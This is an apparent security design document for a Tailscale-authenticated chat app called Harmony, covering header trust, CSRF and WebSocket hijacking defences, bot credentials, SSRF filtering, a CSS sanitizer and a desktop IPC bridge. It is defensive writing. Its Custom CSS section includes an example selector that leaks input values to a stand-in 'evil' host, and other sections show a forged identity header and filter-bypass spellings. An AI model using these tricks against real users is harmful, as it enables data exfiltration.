# Trust model: authentication via Tailscale identity

Harmony has no passwords and no login page. A person is whoever their Tailscale
identity says they are. This document explains why that is safe, what it depends
on, and where it would break.

## Request path

```
browser ──HTTPS──► Tailscale Serve (on the host, :18470)
                      │  deletes any client-sent Tailscale-* identity headers
                      │  looks up the peer with WhoIs, sets identity headers
                      ▼
               127.0.0.1:8470  (published on loopback only)
                      ▼
                    nginx   adds X-Harmony-Proxy-Secret
                      ▼
              app1 / app2 :8080  (no published ports; docker network only)
```

## What Tailscale Serve guarantees

Verified against the Tailscale source (`ipn/ipnlocal/serve.go`,
`addTailscaleIdentityHeaders`, v1.102.3) and by sending forged headers through a
live Serve endpoint:

- Serve **always deletes** incoming `Tailscale-User-Login`, `Tailscale-User-Name`,
  `Tailscale-User-Profile-Pic`, `Tailscale-Funnel-Request` and
  `Tailscale-Headers-Info` before proxying. A forged
  `Tailscale-User-Login: attacker@example.com` sent through Serve arrived at the
  backend replaced by the caller's real login.
- It then sets those headers only when `WhoIs` resolves the source address to a
  node **that is not tagged**. Tagged nodes (servers, CI runners) and traffic from
  the local machine get no identity headers at all.
- Funnel (public internet) traffic gets `Tailscale-Funnel-Request: ?1` and no
  identity.
- Display names containing non-ASCII characters are sent RFC 2047 Q-encoded
  (`=?utf-8?q?...?=`), so the app decodes them. Invalid UTF-8 becomes an empty
  string.

The identity is the Tailscale login name, which is cryptographically tied to the
WireGuard key of the device the request came from. Nobody can claim another
user's identity without that user's device key.

## What the app checks on every authenticated request

| Check                                                                                                      | Rejects                  | Why                                                                                                                                                   |
| ---------------------------------------------------------------------------------------------------------- | ------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------------------- |
| `X-Harmony-Proxy-Secret` matches (constant-time compare)                                                   | `403 proxy_required`     | Only nginx knows the secret. Another container on the Docker network that talks to `app1:8080` or `app2:8080` directly cannot forge identity headers. |
| `Tailscale-Funnel-Request` absent                                                                          | `403 funnel_not_allowed` | Defense in depth if Funnel is ever enabled on this port by mistake.                                                                                   |
| `Tailscale-User-Login` present                                                                             | `401 no_identity`        | Tagged nodes and anything else without a user identity.                                                                                               |
| Optional login allowlist                                                                                   | `403 not_allowed`        | Limits access to named people even if more users can reach the node.                                                                                  |
| `Origin` equals the configured public origin, on every state-changing request and on the WebSocket upgrade | `403 bad_origin`         | See below.                                                                                                                                            |

### Why the Origin check matters most

Header-based identity is **ambient**: the browser's Tailscale client attaches
the user's identity to every request that reaches Serve, no matter which web
page started it. That is the same property cookies have, so the same attacks
apply. If a tailnet user visits a malicious site, that site's JavaScript could
`fetch()` the chat API or open a WebSocket to it, and the request would arrive
fully authenticated.

- For `fetch`/form posts that is classic **CSRF**.
- For WebSockets it is **cross-site WebSocket hijacking (CSWSH)**. Browsers do
  not apply CORS to WebSocket handshakes, so the attacker could read the stream.

Browsers always send an `Origin` header on these requests and page scripts
cannot change it. The app therefore rejects any non-GET request or WebSocket
upgrade whose `Origin` is missing or differs from the chat's own origin. GET
endpoints have no side effects, and CORS stops a foreign page from reading
their responses.

## Roles, permissions and who can see what

Authentication says who someone is; roles decide what they may do in a server
([permissions.md](../permissions.md)). The checks live in one service on the server; the client hides
controls only as a convenience and every request is checked again.

- **The owner and instance admins can see every channel, private ones included.** Before roles a
  private channel was invisible to everyone who had not been added to it, the owner and admins
  included. Now both hold every permission, so they are members of every channel and receive its
  live events. This is deliberate: a server must stay
  recoverable and moderatable when the person who made a private channel is gone, and the instance
  admin is the person who runs the machine and could read the database anyway. The consequence is
  that nothing said in a private channel is private from them. The migration added them to the
  existing private channels.
- **Hierarchy.** Nobody can act on a role or member at or above their own highest role, and nobody
  can hand out a permission they do not hold. The owner and instance admins are exempt, and only the
  owner can transfer a server.
- **Bots** are ordinary members under the same rules, plus their token scopes, and cannot use the
  role, overwrite, nickname, kick or transfer endpoints.
- **Presence is scoped.** Whether someone is online, idle or on do-not-disturb is delivered only to
  people who share a guild or a DM with them, and `GET /api/presence` lists only those people.
  Before this, every connected socket received every user's presence and `GET /api/presence` listed
  everybody online, so any member of the instance could learn whether a stranger (someone in no
  guild or DM with them) was online and when they came and went. That small leak is closed. What
  stays visible: people you share a guild with see your presence, and a DM keeps showing it even
  after you both leave the guild you met in (a DM is a standing relationship; leaving the DM is not
  possible today). Users invisible to a viewer are not distinguishable from offline ones.
  Bounds: presence follows membership as the server knows it, and a socket's presence topics are
  updated from the same events that update its other subscriptions, so a removed member stops
  receiving presence with the `guild.removed` event. A member kicked on one instance can keep
  receiving presence until that event reaches the instance their socket is on (one Redis hop).
- **Residual risk.** Permission data is cached in each app process and invalidated over Redis,
  with a five-minute reload as a safety net. If Redis loses an invalidation message, an instance
  can keep applying an old role set for up to five minutes, so a permission that was just revoked
  may still work on that instance. Access to a channel is not subject to this: it is the
  `channel_members` table, updated in the same transaction as the change, and every send and read
  checks it in the database.

## Network exposure

- nginx is published on `127.0.0.1:8470` only (and the bot ingress on `127.0.0.1:8471`, see
  below). Other tailnet peers and LAN devices cannot reach it directly; connecting to
  `<tailnet-ip>:8470` is refused. The only route in from the network is through Serve.
- The app container publishes no ports.
- With [voice](#voice-channels) installed, the media server publishes one UDP port on the server's
  Tailscale address. Nothing else is reachable from the network, and without voice nothing is.
- Postgres and Redis publish no ports and sit on the project's own Docker network.

## Voice channels

Voice is optional and not installed by default ([voice.md](../voice.md)). It adds one container,
LiveKit, and one way in that does not pass through Tailscale Serve, because Serve cannot carry UDP.

| Way in                            | Who can use it                              | What protects it                                                                                |
| --------------------------------- | ------------------------------------------- | ----------------------------------------------------------------------------------------------- |
| `/livekit/rtc…` through Serve     | Anyone who can open Harmony's address       | A pass signed by the app; nginx forwards only this path and answers 404 for the rest            |
| UDP 7882 on the Tailscale address | Devices on the tailnet that its ACLs let in | Encrypted WebRTC (DTLS-SRTP); packets that belong to no connection made with a pass are dropped |
| LiveKit's admin API (`/twirp`)    | Containers on Harmony's Docker network      | The API secret; nginx never forwards it                                                         |
| `POST /api/voice/webhook`         | Anyone who can open Harmony's address       | A signature over the body with the API secret; a valid call only makes the app look again       |

- **Who gets in is decided by the app, not by LiveKit.** `POST /api/voice/channels/:id/join` checks
  membership, `view_channel`, `connect_voice` and the limits, then signs a pass for one channel and
  one person that is valid for 60 seconds. It names what may be sent: the microphone with
  `speak_voice` and no moderator mute; the camera and the screen each only with `speak_voice` and
  `share_video` and while an admin has that kind switched on. LiveKit refuses everything else, so a
  changed client gains nothing. Rooms are never created by a client.
- **Who stays in is checked again.** A permission change, kick, deleted channel or revoked login
  makes the app compare everyone in a call with their rights and cut what no longer fits. The same
  comparison runs every 15 seconds (`VOICE_SWEEP_MS`), so a lost message delays removal by that long
  at most while the media server answers. Switching cameras or screen sharing off works the same way:
  LiveKit takes the running ones out of the call. A pass used a second time within its minute gets
  nobody further: the same comparison cuts the connection if the rights are gone.
- **Who sees a picture.** Everyone who may join the channel can be sent every camera and shared screen
  in it; there is no separate permission to watch. The app asks for a shared screen only when its
  user presses Watch. The list of viewers is what the apps report about themselves, so a changed
  client could watch without being on it.
- **The highest quality is a limit the app keeps, not the server.** LiveKit checks what kind of
  picture someone sends, not its size. A changed client could send a larger one.
- **Not end-to-end encrypted.** Sound and pictures are encrypted between each device and the server and decrypted
  inside the LiveKit container to be passed on. The host can listen and look, as it can read messages.
  Harmony records nothing, and the LiveKit service that can record (Egress) is not part of the stack.
- **No address leaks to outsiders.** LiveKit's default is to ask public STUN servers; both sides have
  that switched off. The people in a call send sound and pictures to the server only, never to each other.
- **The secret** `LIVEKIT_API_SECRET` is in `.env`. It is shared by the app and LiveKit and never
  reaches a browser. nginx blanks the proxy secret, the cookies and the identity headers before it
  forwards to LiveKit, and does not log these requests, because the pass is in their address.
- **The microphone, the camera and the screen.** The app sends no `Permissions-Policy` or CSP that
  concerns them: browsers allow them to the page's own origin only, and ask the person first. Harmony
  opens the microphone when someone joins a channel where they may speak or runs the microphone test,
  and the camera only when its button or its test is pressed. What of the screen is shown is picked
  in the browser's own window every time. All of them stop when the call ends, and the camera and
  the screen also when the person changes to another voice channel.

## What we trust (residual risk)

- **The host.** Any process on the host can connect to `127.0.0.1:8470` and send
  arbitrary identity headers, because nginx cannot tell Serve apart from another
  local process. This is the standard assumption for header-auth behind a
  reverse proxy. Anyone with code execution on the host can already read the
  database, so it adds no new capability.
- **Tailscale's control plane** to map node keys to users correctly.
- **The proxy secret** stays secret: it lives in `.env`, which is never
  committed.

## Development mode

`NODE_ENV=development` with `DEV_AUTH_LOGIN` set replaces the Tailscale identity
and the proxy secret with a fixed fake identity, so the app can run without
Serve or nginx. Two rules keep this from reaching a real deployment:

- `loadConfig` refuses to start when `DEV_AUTH_LOGIN` is set under any other
  `NODE_ENV`, and the auth policy only receives a dev identity when
  `NODE_ENV=development`.
- The `Origin` check still applies to every state-changing request and the
  WebSocket upgrade.

To let tests act as several people at once (two browser contexts, one per user),
a dev-mode server also honors a **`dev_login` cookie**, for example
`dev_login=ada@example.com`. It overrides the fixed identity for that request
only, and only when all of these hold:

- the policy is a development policy (`NODE_ENV=development` and `DEV_AUTH_LOGIN`
  set), so a production policy never reads the cookie;
- the value matches `^[a-z0-9._+-]{1,64}@example.com$` (a reserved domain, so it
  cannot impersonate a real tailnet login); anything else, including malformed
  encodings, falls back to the configured identity;
- the `ALLOWED_LOGINS` allowlist, if set, still applies to the resulting login.

Unit tests (`apps/server/tests/unit/policy.test.ts`) cover the cookie being
ignored by a proxy-secret policy, by a production config, and when malformed
or off-domain.

## Considered and rejected

- **Calling `tailscale whois` from the app** to re-verify the `X-Forwarded-For`
  address. It would need the tailscaled LocalAPI socket mounted into the
  container. That socket grants far more than read-only lookups, so it is a worse
  trade than trusting Serve's headers, which the source shows are always
  rewritten.
- **Embedding Tailscale in the app (`tsnet`)** so the app sees peer identity
  directly. It is Go-only; the Node bindings are immature.
- **Passwords or OAuth as well.** Out of scope: the point is that the network
  identity _is_ the login.

## Bots and integrations

Machine clients never use identity headers. They authenticate with their own credentials, and
those paths are deliberately separate from the human one above.

### Credentials

| Client                  | Credential                                                                             | Stored as                                                    |
| ----------------------- | -------------------------------------------------------------------------------------- | ------------------------------------------------------------ |
| Bot calling the API     | `Authorization: Bot hb_<botId>_<43 char base64url secret>`                             | SHA-256 of the secret (`bots.token_hash`)                    |
| Incoming webhook sender | The secret in the URL path `/api/webhooks/:id/:token`                                  | SHA-256 (`webhooks.token_hash`)                              |
| Bot answering a command | The interaction token in `/api/interactions/:id/:token/followup`, valid for 15 minutes | SHA-256 (`interactions.token_hash`)                          |
| Server calling a bot    | HMAC signature with the bot's signing secret (below)                                   | The signing secret itself (`bots.signing_secret`), see below |

- Secrets are 32 random bytes (256 bits), so a fast hash is enough: there is nothing to guess
  and nothing for a slow hash to slow down. Lookups go by id and compare with `timingSafeEqual`;
  an unknown id costs the same comparison against a dummy hash. Tokens are shown once, on
  creation or rotation, and rotating replaces the hash, which revokes the old token on the very
  next request (no caching of bot credentials).
- A bot's token is as powerful as the bot: it acts with exactly the guild and channel
  memberships the bot has, limited by its scopes (`messages.read`, `messages.write`,
  `reactions.write`, `channels.read`, `commands`, `events`). Endpoints that change who has
  access (guilds, invites, channels, uploads, bot management, webhooks) are human-only, and any
  route that does not declare a bot scope is closed to bots by default.
- The signing secret has to be usable to compute a MAC, so it cannot be stored hashed. It is
  kept in the database in the clear; the database already holds everything a bot can reach.

### Why `Authorization: Bot` skips the Origin check and ignores Tailscale headers

Human identity is ambient (the browser's tailnet connection adds it to anything the page does),
which is why the Origin check exists. A bot token is the opposite: it is never attached
automatically. A script in a victim's browser cannot add an `Authorization` header to a
cross-site request without a CORS preflight, and the app sends no CORS headers, so the browser
blocks that request before it is sent. There is nothing for an Origin check to protect on this
path.

For the same reason, once an `Authorization: Bot` header is present it alone decides the
request: the `Tailscale-*` headers, the proxy secret and the Origin are not read at all, and a
wrong token is `401` with no fallback to a human identity. A request that carries a valid bot
token and `Tailscale-User-Login: admin@...` acts as the bot, never as the admin. Logins under
`@bots.harmony.invalid` (the synthetic logins of bots and webhook authors) are also refused on
the human path.

The proxy-secret check is not required for bot requests, so that integrations can reach the app
through the host-local ingress below, which does not hold the secret.

### Host-local ingress

nginx has a second listener, published as `127.0.0.1:8471`, for scripts running on the host
(cron jobs, Uptime Kuma, a bot process). It forwards only `POST /api/webhooks/*`,
`POST /api/interactions/*` and requests with an `Authorization: Bot` header; every other path
and method is a 404 from nginx. It never adds `X-Harmony-Proxy-Secret` and blanks the secret
and all `Tailscale-*` headers, so nothing that arrives there can ever be authenticated as a
human even if the app were misconfigured. Like the main listener it is loopback-only; the same
residual risk applies: anything on the host can reach it, but all it can use is a credential it
already holds.

### Signed requests to bots

The server calls a bot's `interactionsUrl` (slash commands) and `eventsUrl` (outgoing events).
Each request carries

- `X-Harmony-Timestamp`: unix seconds,
- `X-Harmony-Signature`: `v1=` + hex `HMAC-SHA256(signingSecret, timestamp + "." + rawBody)`,
- for events, `X-Harmony-Delivery-Id`, stable across retries.

`verifySignature()` in `@harmony/shared/signature` recomputes the MAC over the raw bytes,
compares in constant time and rejects timestamps more than 5 minutes from now, which bounds
replay of a captured request. The timestamp is part of the signed string, so it cannot be
changed without breaking the signature. Receivers that cannot tolerate duplicates should
deduplicate on the delivery id. The signing secret is generated at bot creation, shown once and
can be rotated.

### SSRF: the server makes requests to addresses users choose

`interactionsUrl` and `eventsUrl` make the server connect to a URL supplied by a user. Left
alone, a tailnet guest could point it at the Docker network (the database, Redis), host-local
admin panels, other tailnet nodes, or a cloud metadata address, and use the bot's visible
behavior (status, delivery log) as an oracle. Every outbound request therefore goes through
`safeFetch`:

1. The URL must be `http` or `https` and carry no credentials. The WHATWG URL parser
   normalizes decimal, octal, hex and shortened IPv4 spellings (`2130706433`, `0177.0.0.1`,
   `127.1`) to dotted quads before any check, so they are classified as what they are.
2. The host is resolved **once**. Names equal to `localhost` or ending in `.localhost` are
   treated as loopback without consulting DNS.
3. Every resolved address must be public. Refused: `0.0.0.0/8`, `10/8`, `100.64/10` (CGNAT,
   which contains the tailnet addresses), `127/8`, `169.254/16` (including `169.254.169.254`),
   `172.16/12`, `192.0.0/24`, `192.168/16`, `198.18/15`, the documentation ranges, multicast,
   `240/4`; for IPv6 everything outside global unicast `2000::/3` (so `::`, `::1`, `fc00::/7`,
   `fe80::/10`, `ff00::/8`) plus `2001::/23` and documentation space. IPv4-mapped (`::ffff:a.b.c.d`),
   NAT64 (`64:ff9b::/96`) and 6to4 (`2002::/16`) addresses are unwrapped and the embedded IPv4
   address is classified. If any answer is private the request is refused, not filtered.
4. The socket is opened to the vetted address through a custom `lookup` on the undici agent,
   so a name that resolves differently a moment later (DNS rebinding) cannot change the
   destination. TLS still validates the certificate against the original hostname.
5. Redirects are never followed, the response body is cut off at 64 KiB, and the request has a
   hard deadline (3 s for interactions, 5 s for events).

The check runs when a URL is saved (so a mistake is reported immediately, as `400
url_not_allowed`) **and again on every request**, because DNS can change after saving.

The one exception is homelab integrations that really do live on private addresses. A bot whose
owner is an instance admin may reach a private destination only if the host matches
`OUTBOUND_PRIVATE_ALLOWLIST` (comma-separated hostnames, IPs or CIDRs; empty by default). A
hostname entry matches that host name; an IP or CIDR entry must contain every address the name
resolves to. Bots of ordinary users never get the exception, and an entry in the allowlist does
nothing for them. Keep the list as narrow as the integration needs (for example a single
container name), never a whole private range, and remember that anything in it becomes
reachable by that admin's bots.

Residual risk: an admin's bot can reach allowlisted internal services with fixed-shape JSON
POSTs, which is the point of the allowlist. Responses are not shown to users beyond the
delivery log's status code and a short error string.

### Gateway delivery: bots that connect out

A bot with no `interactionsUrl` / `eventsUrl` is served over its own WebSocket instead of by a
request from the server.

- **Authentication** is the bot token on the upgrade, exactly as for REST: the token alone decides,
  Tailscale headers and the Origin are ignored, a wrong token is `401`. Interactions and events are
  only ever published to the connection of the bot they belong to (the topic is a random per-connection
  id that is never shown to anyone), and the interaction `token` in a response is checked against the
  stored hash and the answering bot, so one bot cannot answer another's interaction even if it learned
  an id.
- **Scopes still decide.** `interaction.respond` needs `commands`; `event.ack` and `resume` need
  `events`; events of messages and reactions still need `messages.read`, and channel membership still
  decides what a bot hears, as on the HTTP path. People cannot send gateway frames (`bot_only`).
- **Why no URL is safer.** The server makes no outbound request on the bot's behalf, so there is no
  SSRF surface for that half (no URL to validate, resolve, pin or allowlist, and no allowlist entry that
  widens what an admin's bot can reach), and the bot opens no inbound port, so nothing is exposed to the
  tailnet or the internet and nothing needs the signing secret. The HTTP mode keeps its guard
  unchanged.
- **What it does not remove.** The token is still a bearer credential: anyone holding it can connect as
  the bot, take the interactions (it receives the interaction token) and read the events its scopes
  allow. Revocation is immediate: rotating the token, deleting the bot or removing any of its scopes
  publishes a revoke on Redis (`harmony:gateway:revoke`), and every instance closes that bot's open
  sockets with code 4001 and a reason (`token rotated`, `bot deleted`, `scopes reduced`). A socket keeps
  the scopes it connected with, so a reduced bot must reconnect to get the smaller set; adding a
  scope does not close anything. A revoke published while an instance is briefly disconnected from
  Redis is missed by that instance, and its sockets then end at the next restart or when the bot
  fails authentication on reconnect.
- **Resource limits.** At most 3 sockets per bot, counted in Redis across instances, a separate
  inbound frame budget, 16 KiB per frame, a pending-interaction marker in Redis that expires with the
  deadline, and an event backlog per bot that is capped and aged out. A bot that connects and never
  answers costs the invoker one deadline; one that never connects costs nothing, because the server
  fails the invocation immediately.
- **Redis is trusted.** Presence and routing live in Redis, like every other realtime delivery; anyone
  who can write to Redis could redirect frames, but Redis publishes no ports.

### Webhook and interaction endpoints are unauthenticated by design

`POST /api/webhooks/:id/:token` and `POST /api/interactions/:id/:token/followup` skip the
identity, Origin and per-user rate-limit checks because the path token is the credential,
exactly like Discord's webhook URLs. They are protected by the 256-bit token (constant-time
compare, wrong id and wrong token are indistinguishable), a per-webhook rate limit (30 per
minute, `429` with `Retry-After`), the message size limits, and `@everyone`/`@here` stripping.
Treat a webhook URL like a password: anyone holding it can post to that channel until the
webhook is deleted. Failed guesses are not rate limited per source; at 256 bits that is not a
practical attack, but it is the thing to add first if the surface ever becomes public.

### Webhook templates, presets and signatures

Webhook formats turn an unauthenticated sender's body into a message, so the conversion is
treated as handling hostile input.

- **Templates are data, not code.** A template is validated JSON (strict keys, string length caps,
  at most 100 placeholders, at most 10 fields) whose strings may hold `{{path | filter}}`
  placeholders. The only operations are a lookup and five fixed filters (`upper`, `lower`,
  `truncate`, `default`, `json`). There is no `eval`, loop, condition, function call, regular
  expression from the template, network access or file access, so a template author (a guild
  manager) cannot run anything on the server. Scripts, if they ever exist, will be a separate
  feature with their own sandbox and review (`NOTES.md`).
- **Lookups cannot reach the runtime.** Paths are split into segments; `__proto__`, `constructor`
  and `prototype` are refused when the template is saved, and the renderer reads only a body's own
  properties and array indices, so neither a key in the JSON body nor a path can reach an
  object's prototype. Paths are at most 12 segments, and a missing step renders as empty.
- **Output is bounded and defused.** One substituted value is cut at 10,000 characters and a
  rendered string at about four times the 2000-character message limit, then the whole message is
  clamped to the embed limits. A body is parsed by the framework (the 1 MB limit at the proxy and
  in Fastify applies), and the template only reads the parts it names, so a large body costs its
  parse time and nothing more. `@everyone` and `@here` are defused in everything rendered, however
  they arrived, and links that are not `http(s)` are dropped (an embed `url` of `javascript:` never
  reaches a client).
- **No outbound requests.** Presets and templates only read the body; `safeFetch` is not involved.
- **Presets read, they do not trust.** Each preset treats the body as untyped data, ignores
  fields it does not know and cannot throw on a surprising shape; unknown events become one short
  line or nothing. Bodies that lie about who sent them are no worse than before: the sender of a
  Discord-format body could already post anything to the channel with the URL.
- **Signatures.** `github` and `forgejo` webhooks can require an HMAC-SHA256 over the raw request
  body. The comparison is constant time and happens after the path token is checked and before the
  body is interpreted. The secret is stored in the clear in the `webhooks` row, like a bot's
  signing secret, because verifying an HMAC needs the secret itself; it is never returned by any
  endpoint (only `hasSecret`), so a database or backup compromise exposes it but an API reader
  cannot. A signature does not replace the token: it adds proof that the body was not altered and
  that the sender knows the secret, which helps when a URL ends up in a log. There is no replay
  protection, because neither GitHub nor Forgejo sign a timestamp.
- **Preview** renders a sample for a guild manager and posts nothing. It does the same work as the
  live endpoint on a body the manager typed, behind the normal identity, Origin and
  `manage_guild` checks.

## Profiles, custom emoji and perks

**Uploaded avatars, banners and emoji** go through the same upload path as every other file:
the type comes from the file's own bytes (never the client's claim), dimensions come from the
header, and downloads are served with `nosniff`, a `default-src 'none'; sandbox` policy and
`Content-Disposition: inline` only for PNG, JPEG, GIF and WebP. They are readable by any signed-in
user (like guild icons and banners), because they appear next to messages in servers the viewer is
in and in invite previews. That makes their ids public inside the instance; the files are not
secrets. The orphan sweep skips any upload referenced by `user_profiles` or `guild_emoji`.
Animation is detected by reading headers only (GIF block walk, WebP `VP8X` flag, APNG `acTL`), and
files are never decoded on the server. Colors are integers validated to 24 bits and reach the page
as CSS custom properties, so a profile cannot inject CSS. A look is ids from a fixed list and up to
two colors; the artwork is in the client. Bios and statuses render through the
message Markdown subset (no headings, images or raw HTML).

**Visibility**: `GET /api/users/:id/profile` answers 404 to anyone who shares neither a guild nor a
DM with the user, so profiles do not leak to strangers on the same instance. `user.updated` goes
only to that audience.

**Perk enforcement points** (all server-side; the UI only hides or badges controls):

| Perk                   | Enforced in                                                                                            |
| ---------------------- | ------------------------------------------------------------------------------------------------------ |
| `animated_avatar`      | `PATCH /api/me/profile`: animated avatar files are refused without it                                  |
| `profile_banner_image` | `PATCH /api/me/profile`: a banner attachment is refused without it                                     |
| `profile_styles`       | `PATCH /api/me/profile` refuses to put a look on; without the perk a stored look is not sent to anyone |
| `cross_server_emoji`   | message send/edit (token sanitizing) and reactions (`EmojiService.usable`)                             |
| `larger_uploads`       | `POST /api/uploads`: the byte limit is chosen per user while streaming                                 |
| `extra_themes`         | `POST /api/me/themes`: the count limit is 20, or 100 with the perk                                     |
| `custom_status_emoji`  | `PATCH /api/me/profile`: custom emoji in the status                                                    |

Perks are not a security boundary against other users, only a policy lever for the admin. Grants
are admin-only endpoints with `granted_by` and `granted_at` recorded. The effective set is cached
per user in each process and invalidated over Redis on a grant or revoke; a missed message is
corrected within five minutes. `PERKS_DEFAULT=all` is the default because this is a friends
server; set `PERKS_DEFAULT=none` (or a list) to restrict.

## GIFs

GIFs come from KLIPY, an outside service, and are off until an instance admin adds a key. Without a key
no browser contacts KLIPY (except for GIFs sent before the key was removed).

**The key is not a secret inside the instance.** KLIPY's integration rules want requests to come from
each person's own browser, not through our server, and the key is part of the address of every
request. `GET /api/gifs` therefore gives it to every signed-in person, and it is visible in their
browser's developer tools. Someone who copies it can use up its hourly limit; it opens nothing in Harmony.
Use it only for Harmony, and replace it at KLIPY if it is misused. It is never in a WebSocket
frame, bots cannot read it, and only instance admins can change it.

**What KLIPY sees.** Anyone who opens the picker sends KLIPY their IP address, what they search for,
their browser's language and a `customer_id`. Anyone who merely has a chat with a GIF on screen loads
the file from KLIPY, so it sees their IP address and that file, also if they never use the picker.
Searches carry no cookies; files are ordinary image and video requests. Neither carries a referrer (the
page sets the `same-origin` referrer policy), so KLIPY is not told this server's address. The `customer_id` is an HMAC of the user id with a random
value kept in the database: the same for one person every time, and not traceable to a login or an id
without that value. Harmony does not use KLIPY's share reports. A server that does not want this switches
the GIFs module off; an instance leaves the key out, or sets `MODULES_DISABLED=gifs`.

**What a message may point at.** A GIF is sent as data, so the server checks every address: `https`, one
of three KLIPY media hosts, no port or credentials, and the right file ending. Anything else is
`400`, and the client checks again before it loads a file. A crafted GIF cannot make other people's browsers
contact a host of the sender's choosing. The title is text from KLIPY or from the sender: it is rendered as
text only, and `<`, `>` and `@` are removed from the message text so it cannot mention anyone.

**What the server does.** It never calls KLIPY and stores no media, so there is no SSRF surface and no
change to `safeFetch`. The web client is served without a `Content-Security-Policy`, and the one in the desktop
app covers only its bundled pages, so neither had to be opened for KLIPY. If a policy is added to the web
client, it must allow `connect-src https://api.klipy.com` and `img-src` and `media-src` for the three media hosts.

## Custom CSS

Users can opt in to their own stylesheet (Settings, Appearance, Advanced). It is applied only for
that user, in a `<style id="user-custom-css">` after the app's CSS. Nobody else's page ever
receives it.

**Threat.** CSS cannot run script, but `url()` makes the browser send a request. Combined with
attribute selectors (`input[value^="a"] { background: url(https://evil/a) }`) that request can leak
what is on screen to a third party, and a remote `@import` or `@font-face` hands control of the
page's look to someone else. The author of the CSS is the person looking at the page, so the
realistic risk is a user pasting a stylesheet from someone else.

**Measures.** One shared function, `sanitizeCss` in `packages/shared`, runs on the server when
settings are saved (the stored text is always the sanitized text) and again in the browser before
injection, so a row written some other way is still cleaned. It:

- decodes CSS escapes outside strings and drops comments before matching, so `u\rl(`, `\75 rl(`,
  `u/**/rl(` and mixed case are seen as the browser would see them;
- removes `@import`, every `url()` except an inline `data:image/(png|gif|webp|jpeg);base64,`
  image, and image functions that take bare strings (`image-set()`, `cross-fade()`, `src()`);
- removes `@font-face` blocks with a non-inline source;
- removes `expression()`, `behavior:`, `-moz-binding`, `javascript:` and `</style`;
- repeats until the text stops changing, so removing one piece cannot assemble a new `url(`, and
  returns nothing if it never settles.

The text is set with `textContent`, never parsed as HTML. Settings size is capped at 20 KB. SVG
data URLs are not allowed because they can reference further resources.

**Recovery.** `?safe` in the address (or the "Exit" pill it shows) turns off custom CSS and custom
themes for that page load, so a stylesheet that hides the interface can always be undone.

**Not covered.** A stylesheet can still make the interface unusable or misleading for its owner
(hide buttons, restyle text). It cannot reach other users. Theme tokens are validated separately:
only allowlisted semantic tokens, colors as hex, `rgb()` or `hsl()` and bounded lengths, so a
theme string cannot carry `url()`, `var()` or a declaration break-out. Because escapes outside
strings are decoded, selectors that rely on escaped characters (`.sm\:flex`) are rewritten and
need a different spelling.

## Desktop app

The desktop app (`apps/desktop`, Tauri v2) is a window around the user's own Harmony server. It does
not bundle the web client and has no credentials of its own.

### Identity and the server's checks are unchanged

Requests leave the PC through Tailscale and reach Serve like a browser's, so Serve attaches the
identity headers as usual. The page is loaded from the server's origin, so the `Origin` check in
[Why the Origin check matters most](#why-the-origin-check-matters-most) passes without any CORS
change, and no new server endpoint or header is trusted. The one server change is a
`service: "harmony"` field in the `/healthz` body (unauthenticated, no secrets) that lets the setup
page tell Harmony from any other web server.

### The IPC bridge

A webview that loads a remote page can let that page call native commands. That is the sensitive
part of the app: the page is whatever the configured server serves, and a compromised or
malicious server would otherwise gain code on the user's PC. The rules:

1. **Exactly one origin.** Access comes from a capability with `remote.urls` set to
   `<scheme>://<host>[:port]/*` for the configured server and nothing else, and `local: false`.
   It is built from the stored URL at startup and again when the setup page connects. The URL
   is first reduced to its origin (https, or http for `localhost` / `127.0.0.1` only), and the
   host is checked against `[A-Za-z0-9._-]` before it is put into the pattern.
2. **Eight commands.** The capability lists `allow-notify`, `allow-set-badge`, the five title bar
   commands (`window_minimize`, `window_toggle_maximize`, `window_is_maximized`, `window_close`,
   `window_start_dragging`) and `allow-disconnect-server`. There are no shell, filesystem, http,
   opener, updater or core-plugin permissions for the remote page, and none of the core `window`
   or `event` permissions. `build.rs` declares every app command, so Tauri denies any command that
   no capability grants.
3. **Setup commands are local only.** `connect_server`, `known_servers`, `forget_server`,
   `tailscale_status`, `discover_servers` and `tailscale_switch` sit in a separate capability with
   no remote URL, so only the bundled setup page can call them.
4. **Validated arguments.** `notify(title, body, route)` accepts a title of 1 to 100 characters
   and a body of up to 300, neither with control characters (a body may contain newlines), and
   a `route` that is an absolute in-app path (`/...`, not `//...`) of at most 256 characters
   from a restricted alphabet. `set_badge(count)` takes an unsigned integer and clamps it to 999.
   Clicking a notification passes the route back through the same check before the page is told
   to navigate, and the route reaches the page as a JSON-encoded string.
5. **The old origin loses access.** Tauri 2.12 can add capabilities while running but cannot
   remove them, so each command also compares the calling webview's current URL with the
   session's origin and returns `forbidden` when they differ. "Disconnect" (formerly
   "Change server…") clears the session before showing the setup page; connecting sets it to the new origin. After a restart
   only the stored origin has a capability at all.
6. **Navigation is confined.** The webview may show the bundled setup page and the configured
   origin. Any other navigation is cancelled and, for http, https and mailto, opened in the
   system browser; `target=_blank` and `window.open` are denied and opened there too. Redirects
   are not followed when the setup page probes the server.

Verified by a Rust test that sends real IPC requests through Tauri's access control with the
shipped capabilities: the configured origin can call `notify` and the title bar commands, a
different port, scheme, host or look-alike suffix cannot call any of them, no remote page can call
the setup commands (including the Tailscale ones), and the bundled page cannot call `notify` or
`disconnect_server`. The status JSON parser, the ownership classification, the account table
parser and the scan (against local fake servers) have unit tests with made-up names.

### The title bar commands

On Windows the window has no native title bar, so the page draws one and needs to move, minimize,
maximize and close its own window. These are five commands without arguments that act on the
calling `main` window only (no window label, no other window, no size or position values), and
each one checks the caller's URL against the session like `notify`. They are harmless in the hands
of a hostile server for the same reason `notify` is: the server could already make its own page
cover the window, and a minimized, maximized or hidden window is one click to undo. `window_close`
takes the same path as the native close button, so it hides to the tray and never quits the app.
`disconnect_server` only shows the bundled setup page and forgets the stored address; a malicious
server could use it to send the user to the setup page, which is also what a redirect would do.
Core `core:window:allow-*` permissions were not used because they accept a window label and are
scoped by window, not by what the caller may ask for.

### Finding servers on the tailnet

The setup page (never a remote page) can read the local tailnet and offer the Harmony servers it
finds. `tailscale status --json` and `tailscale switch --list` are run directly (no shell) with
fixed arguments and a time limit; `tailscale switch <id>` is only run with an `id` that appears in
a fresh listing from the same tool, so page input never becomes a free-form argument. Devices are
probed with `GET /healthz` over TLS with certificate verification, no redirects, at most 16 at a
time, 1.5 s each, and an answer counts only if it is `{"service":"harmony","status":"ok"}`.

The threat is a device on the tailnet (a shared-in node, another member's machine, a tagged
machine, a compromised peer) that answers like a Harmony server and tricks the user into signing
in or typing into it. It can show a page, but it still cannot call native commands unless it is
the configured origin, and the user never connects to it by accident. Mitigations:

